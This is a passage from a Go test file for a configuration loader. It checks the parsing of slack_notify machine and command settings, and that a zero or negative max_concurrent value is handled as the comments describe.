`)
	if err != nil || c.SlackNotify != (SlackNotifyConfig{Machine: "mini1", SSH: "jflowers@mini1.lan", Command: "gh-slack-notify"}) {
		t.Fatalf("mini1: %+v %v", c.SlackNotify, err)
	}
	c, err = load(`
[slack_notify]
machine = "local"
command = "/opt/bin/gh-slack-notify"
`)
	if err != nil || c.SlackNotify != (SlackNotifyConfig{Machine: "hub", Command: "/opt/bin/gh-slack-notify"}) {
		t.Fatalf("on the hub: %+v %v", c.SlackNotify, err)
	}
	if _, err := load(`
[slack_notify]
machine = "nowhere"
`); err == nil || !strings.Contains(err.Error(), "nowhere") {
		t.Fatalf("an unknown machine: %v", err)
	}
}

// max_concurrent = 0 turns the hub's dispatch off; a negative value is
// clamped to the default.
func TestLoadHubMaxConcurrentZero(t *testing.T) {
	for _, tc := range []struct {
		toml string
		want int
	}{
		{"max_concurrent = 0\n", 0},
		{"max_concurrent = -1\n", 2},
		{"max_concurrent = 3\n", 3},
	} {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := os.WriteFile(path, []byte(tc.toml), 0o644); err != nil {
			t.Fatal(err)
		}
		c, err := Load(path)
		if err != nil {
			t.Fatalf("Load(%q): %v", tc.toml, err)
		}
		if c.MaxConcurrent != tc.want {
			t.Errorf("%q: MaxConcurrent = %d, want %d", tc.toml, c.MaxConcurrent, tc.want)
		}
	}
}
